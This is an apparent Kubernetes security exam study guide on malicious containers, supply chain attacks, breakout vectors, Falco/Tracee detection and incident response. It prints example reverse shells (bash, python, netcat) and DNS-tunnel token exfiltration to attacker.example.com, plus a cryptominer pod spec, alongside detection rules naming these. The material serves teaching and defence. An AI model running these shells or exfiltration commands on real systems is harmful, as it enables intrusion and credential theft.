# Malicious Code Execution and Compromised Applications in Containers

## Overview

This topic addresses the threats posed by malicious containers running within a Kubernetes cluster -- whether introduced through supply chain attacks, compromised base images, or runtime exploitation of legitimate applications. The KCSA exam requires understanding how attackers deploy malicious workloads, how containers can be compromised during their lifecycle, what container breakout techniques exist, and how runtime security tools detect and respond to these threats.

## Key Topics

### Threats from Malicious Containers

Once a malicious container is running in a cluster, it can perform a wide range of attacks depending on its permissions and the cluster's security posture.

```
+-------------------------------------------------------------------+
|                Malicious Container Threat Types                   |
+-------------------------------------------------------------------+
|                                                                   |
|  Cryptomining        | Reverse Shells       | Data Exfiltration  |
|  - Uses stolen       | - Establishes C2     | - Reads secrets,   |
|    compute for       |   channel back to    |   configmaps, and  |
|    cryptocurrency    |   attacker           |   service account  |
|    mining            | - Enables lateral    |   tokens           |
|  - Often first       |   movement           | - Sends data to    |
|    indicator of      |                      |   external servers |
|    compromise        |                      |                    |
+-------------------------------------------------------------------+
```

#### Cryptominers

Cryptominers are the most common payload in Kubernetes attacks because they directly monetize compromised infrastructure:

```yaml
# Signs of a cryptominer pod
apiVersion: v1
kind: Pod
metadata:
  name: monitoring-agent  # Deceptive name
spec:
  containers:
  - name: agent
    image: xmrig/xmrig:latest  # Known mining software
    resources:
      requests:
        cpu: "4"              # High CPU request is a red flag
      limits:
        cpu: "8"
    env:
    - name: POOL
      value: "stratum+tcp://pool.mining.example.com:3333"
    - name: WALLET
      value: "attacker-wallet-address"
```

**Detection indicators:** Unexplained CPU spikes, connections to known mining pool addresses, processes named `xmrig`, `cpuminer`, or `minerd`.

#### Reverse Shells

A compromised container establishes an outbound connection to an attacker-controlled server:

```bash
# Common reverse shell techniques inside a container

# Bash reverse shell
bash -i >& /dev/tcp/attacker.example.com/4444 0>&1

# Python reverse shell
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker.example.com",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Netcat reverse shell
nc attacker.example.com 4444 -e /bin/sh
```

**Detection:** Monitor for unexpected outbound connections, especially to non-standard ports. Egress Network Policies are the primary prevention mechanism.

#### Data Exfiltration

```bash
# Attacker inside a compromised pod reads the service account token
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)

# Uses the token to query the API server for secrets
curl -sk https://kubernetes.default.svc/api/v1/namespaces/default/secrets \
  -H "Authorization: Bearer $TOKEN"

# Exfiltrates data via DNS tunneling (harder to detect)
cat /var/run/secrets/kubernetes.io/serviceaccount/token | \
  base64 | fold -w 63 | while read line; do
    nslookup "$line.attacker.example.com"
  done
```

### Supply Chain Attacks

Supply chain attacks compromise the software delivery pipeline before containers even run in the cluster.

#### Typosquatting

Attackers publish malicious images with names similar to popular legitimate images:

```
Legitimate:                  Malicious (typosquat):
docker.io/library/nginx  ->  docker.io/library/ngnix
docker.io/library/redis  ->  docker.io/library/rediis
gcr.io/google-containers ->  gcr.io/g00gle-containers
```

**Defense:** Use fully qualified image names from trusted registries, never pull from public registries in production.

#### Compromised Base Images

Attackers target popular base images to embed backdoors that propagate to all downstream images:

```dockerfile
# Vulnerable pattern: Using "latest" tag from public registry
FROM python:latest
# If the "latest" image is compromised, all builds inherit the backdoor

# Secure pattern: Use digest-pinned image from private registry
FROM registry.internal.example.com/python@sha256:abc123def456...
```

#### Build Pipeline Attacks

```
+----------+     +---------+     +----------+     +------------+
| Source    | --> | CI/CD   | --> | Registry | --> | Kubernetes |
| Code     |     | Build   |     | Store    |     | Deploy     |
+----------+     +---------+     +----------+     +------------+
     ^                ^               ^                  ^
     |                |               |                  |
  Malicious       Compromised     Tag Override      Image Pull
  Dependency      Build Tool      Attack            Without
  Injection       / Plugin                          Verification
```

**Defense: Image signing and verification with Sigstore/cosign:**

```bash
# Sign an image with cosign
cosign sign --key cosign.key registry.example.com/app:v1.0.0

# Verify an image signature before deployment
cosign verify --key cosign.pub registry.example.com/app:v1.0.0
```

```yaml
# Admission controller policy to require signed images (e.g., Kyverno)
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: require-image-signature
spec:
  validationFailureAction: Enforce
  rules:
  - name: verify-signature
    match:
      any:
      - resources:
          kinds:
          - Pod
    verifyImages:
    - imageReferences:
      - "registry.example.com/*"
      attestors:
      - entries:
        - keys:
            publicKeys: |-
              -----BEGIN PUBLIC KEY-----
              MFkwEwYHKoZIzj0CAQYIKoZIzj0DAQcDQgAE...
              -----END PUBLIC KEY-----
```

### Container Breakout Techniques and Mitigations

A **container breakout** (container escape) occurs when a process inside a container gains access to the host system.

#### Common Breakout Vectors

| Vector | Description | Mitigation |
|---|---|---|
| **Privileged containers** | `privileged: true` disables all containment | Pod Security Standards (Restricted) |
| **Host namespace sharing** | `hostPID`, `hostNetwork`, `hostIPC` | Deny host namespaces in admission |
| **Host path mounts** | Mount `/`, `/etc`, or `/var/run/docker.sock` | Restrict `hostPath` volumes |
| **Kernel exploits** | Exploit kernel vulnerabilities from container | Keep nodes patched, use seccomp |
| **CAP_SYS_ADMIN** | Capability that allows mount, namespace manipulation | Drop all capabilities, add only needed |
| **Writable `/proc/sysrq-trigger`** | Can crash the host | Use read-only root filesystem |
| **Container runtime vulnerabilities** | Exploit containerd/runc bugs (e.g., CVE-2024-21626) | Patch container runtime, use sandboxed runtimes |

#### Mitigations: Pod Security Context

```yaml
# Hardened pod spec that prevents container breakout
apiVersion: v1
kind: Pod
metadata:
  name: hardened-app
spec:
  securityContext:
    runAsNonRoot: true
    runAsUser: 1000
    runAsGroup: 3000
    fsGroup: 2000
    seccompProfile:
      type: RuntimeDefault
  containers:
  - name: app
    image: registry.example.com/app@sha256:abc123...
    securityContext:
      allowPrivilegeEscalation: false
      privileged: false
      readOnlyRootFilesystem: true
      capabilities:
        drop:
        - ALL
        # Only add specific capabilities if absolutely required
        # add:
        # - NET_BIND_SERVICE
    volumeMounts:
    - name: tmp
      mountPath: /tmp
  volumes:
  - name: tmp
    emptyDir: {}
  automountServiceAccountToken: false
```

#### Sandboxed Container Runtimes

For high-security workloads, use sandboxed runtimes that provide an additional isolation layer:

```yaml
# Use gVisor (runsc) for stronger isolation
apiVersion: node.k8s.io/v1
kind: RuntimeClass
metadata:
  name: gvisor
handler: runsc
---
apiVersion: v1
kind: Pod
metadata:
  name: sandboxed-app
spec:
  runtimeClassName: gvisor  # Uses gVisor instead of default runc
  containers:
  - name: app
    image: registry.example.com/app:v1.0.0
```

**Sandboxed runtimes:**

- **gVisor (runsc)** -- Intercepts syscalls with a user-space kernel, reducing the attack surface
- **Kata Containers** -- Runs each pod in a lightweight VM, providing hardware-level isolation

### Detecting Compromised Containers

#### Behavioral Analysis

Runtime security tools monitor container behavior and alert on anomalies:

**Expected behavior (baseline):**

- Process list: `nginx`, `node`, `python` (known application processes)
- Network connections: Only to declared service endpoints
- File access: Only expected paths

**Anomalous behavior (compromise indicators):**

- New unexpected processes (`/bin/sh`, `curl`, `wget`, `nmap`, `xmrig`)
- Outbound connections to unknown IPs or unusual ports
- File writes to sensitive paths (`/etc/shadow`, `/root/.ssh/`)
- Reading `/var/run/secrets/kubernetes.io/serviceaccount/token`
- Unexpected system calls (`ptrace`, `mount`, `unshare`)

#### Falco -- Runtime Security Monitoring

**Falco** is a CNCF graduated project that monitors system calls and detects anomalous container behavior:

```yaml
# Falco rule: Detect reverse shell in container
- rule: Reverse Shell in Container
  desc: Detect a process creating a reverse shell in a container
  condition: >
    spawned_process
    and container
    and proc.name in (bash, sh, dash)
    and fd.type = ipv4
    and fd.direction = out
  output: >
    Reverse shell detected (user=%user.name container=%container.name
    image=%container.image.repository command=%proc.cmdline
    connection=%fd.name)
  priority: CRITICAL
  tags: [container, network, shell, mitre_execution]

- rule: Cryptominer Detection
  desc: Detect known cryptominer processes
  condition: >
    spawned_process
    and container
    and proc.name in (xmrig, minerd, cpuminer, minergate, stratum)
  output: >
    Cryptominer process detected (user=%user.name container=%container.name
    image=%container.image.repository process=%proc.name
    cmdline=%proc.cmdline)
  priority: CRITICAL
  tags: [container, cryptomining, mitre_execution]

- rule: Unexpected Service Account Token Read
  desc: Detect non-standard process reading the SA token
  condition: >
    open_read
    and container
    and fd.name = /var/run/secrets/kubernetes.io/serviceaccount/token
    and not proc.name in (allowed_sa_readers)
  output: >
    Service account token read by unexpected process
    (user=%user.name container=%container.name process=%proc.name
    file=%fd.name)
  priority: WARNING
  tags: [container, credentials, mitre_credential_access]
```

#### Tracee -- eBPF-Based Runtime Security

**Tracee** (by Aqua Security) uses eBPF for deep system-call tracing with lower overhead:

```bash
# Run Tracee as a DaemonSet to monitor all containers
# Detect container escape attempts
tracee --trace event=cap_capable,security_file_open \
       --trace container=new \
       --output format:json
```

### Response Procedures

When a compromised container is detected, follow an incident response workflow:

```
1. DETECT     -> Falco/Tracee alert fires
2. ISOLATE    -> Apply NetworkPolicy to block all egress
3. CAPTURE    -> Snapshot container filesystem and memory
4. ANALYZE    -> Examine processes, network, files
5. REMEDIATE  -> Delete compromised workload, rotate credentials
6. RECOVER    -> Deploy clean workload, verify integrity
7. POST-MORTEM -> Root cause analysis, update defenses
```

**Isolation via Network Policy:**

```yaml
# Emergency isolation: Block all traffic to/from compromised pod
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: isolate-compromised-pod
  namespace: production
spec:
  podSelector:
    matchLabels:
      app: compromised-app
  policyTypes:
  - Ingress
  - Egress
  # Empty ingress/egress arrays = deny all traffic
```

**Forensic capture before deletion:**

```bash
# Capture the container filesystem for forensic analysis
kubectl cp production/compromised-pod:/etc/passwd /tmp/forensics/passwd
kubectl exec -n production compromised-pod -- tar czf - / > /tmp/forensics/rootfs.tar.gz

# Capture running processes
kubectl exec -n production compromised-pod -- ps auxwww > /tmp/forensics/processes.txt

# Capture network connections
kubectl exec -n production compromised-pod -- cat /proc/net/tcp > /tmp/forensics/netstat.txt

# Delete the compromised workload
kubectl delete pod compromised-pod -n production --grace-period=0

# Rotate all secrets the pod had access to
kubectl delete secret app-secrets -n production
kubectl create secret generic app-secrets -n production \
  --from-literal=db-password="$(openssl rand -base64 32)"
```

## Practice Example

**Scenario:** Your container image scanning tool reports that a base image used across 30 deployments has a critical CVE that allows remote code execution. An attacker could exploit vulnerable pods to run arbitrary code.

**Mitigation: Multi-layered defense.**

```yaml
# 1. Pod Security: Minimize what a compromised container can do
apiVersion: v1
kind: Pod
metadata:
  name: hardened-deployment
  labels:
    app: web
spec:
  securityContext:
    runAsNonRoot: true
    runAsUser: 65534
    seccompProfile:
      type: RuntimeDefault
  containers:
  - name: web
    image: registry.example.com/web@sha256:verified-digest...
    securityContext:
      allowPrivilegeEscalation: false
      readOnlyRootFilesystem: true
      capabilities:
        drop:
        - ALL
    resources:
      limits:
        cpu: "500m"
        memory: "256Mi"
  automountServiceAccountToken: false
---
# 2. Network Policy: Restrict what a compromised container can reach
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: web-egress-restriction
  namespace: production
spec:
  podSelector:
    matchLabels:
      app: web
  policyTypes:
  - Egress
  egress:
  # Only allow DNS and the backend service
  - to:
    - namespaceSelector: {}
      podSelector:
        matchLabels:
          k8s-app: kube-dns
    ports:
    - protocol: UDP
      port: 53
  - to:
    - podSelector:
        matchLabels:
          app: backend
    ports:
    - protocol: TCP
      port: 8443
```

## Key Points to Remember

- **Cryptominers are the most common malicious payload** in Kubernetes attacks, detectable through CPU anomalies and connections to mining pools.
- **Supply chain attacks** (typosquatting, compromised base images, build pipeline attacks) are a major threat; defend with **image signing (cosign/Sigstore)** and **digest-pinned images**.
- **Container breakouts** exploit privileged containers, host namespaces, host path mounts, or kernel vulnerabilities -- prevent with **Pod Security Standards (Restricted profile)**.
- **Falco** (CNCF graduated) and **Tracee** are key runtime security tools that detect compromised containers through syscall monitoring and behavioral analysis.
- **Sandboxed runtimes** (gVisor, Kata Containers) provide defense-in-depth by adding an additional isolation layer beyond standard Linux containers.
- **Incident response for containers** follows: Detect, Isolate (Network Policy), Capture (forensics), Analyze, Remediate, Recover, Post-Mortem.
- **Disabling `automountServiceAccountToken`** and enforcing **read-only root filesystems** significantly reduce what an attacker can do from inside a compromised container.

## Study Resources

- [Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/)
- [Pod Security Admission](https://kubernetes.io/docs/concepts/security/pod-security-admission/)
- [Runtime Class](https://kubernetes.io/docs/concepts/containers/runtime-class/)
- [Falco Documentation](https://falco.org/docs/)
- [Sigstore / cosign](https://docs.sigstore.dev/)
- [CNCF Supply Chain Security Best Practices](https://github.com/cncf/tag-security/blob/main/supply-chain-security/supply-chain-security-paper/CNCF_SSCP_v1.pdf)
- [SLSA Framework](https://slsa.dev/)

## Hands-On Practice

Labs for this topic: [../../labs/04-kubernetes-threat-model/](../../labs/04-kubernetes-threat-model/)
